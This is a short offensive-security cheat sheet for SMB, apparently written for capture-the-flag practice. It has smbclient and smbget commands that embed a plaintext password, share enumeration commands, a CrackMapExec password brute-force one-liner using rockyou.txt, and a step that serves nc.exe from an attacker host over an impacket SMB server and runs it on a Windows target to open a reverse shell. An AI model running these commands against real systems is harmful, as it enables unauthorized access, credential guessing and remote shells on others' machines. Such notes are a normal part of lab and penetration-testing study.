* ```smbclient //10.10.210.209/milesdyson -U=milesdyson%')s{A&2Z=F^n_E.B`'```

* ```smbget -R smb://10.10.210.209/milesdyson/notes/important.txt -U=milesdyson%')s{A&2Z=F^n_E.B`' ```

### Get Sharenames
```smbclient -L 10.10.1.X -U=svc-admin%'password'```
### Connect to a share
```smbclient \\\\10.10.1.228\\Sharename -U=svc-admin%'pw'```

### Brute force via CrackmapexecPermalink
`crackmapexec smb target -u user/file -p rockyou.txt`

https://github.com/byt3bl33d3r/CrackMapExec/wiki/Using-Credentials,-NULL-Sessions,-PtH-Attacks

### Download payload and trigger the reverse shell
```
python /some/path/impacket/examples/smbserver.py theDir .

// on windows target or RCE
copy \\<attackIP>\theDir\nc.exe C:\nc.exe;C:\nc.exe <attackIP> <PORT> -e cmd.exe
```

### Alternative
https://github.com/CiscoCXSecurity/enum4linux
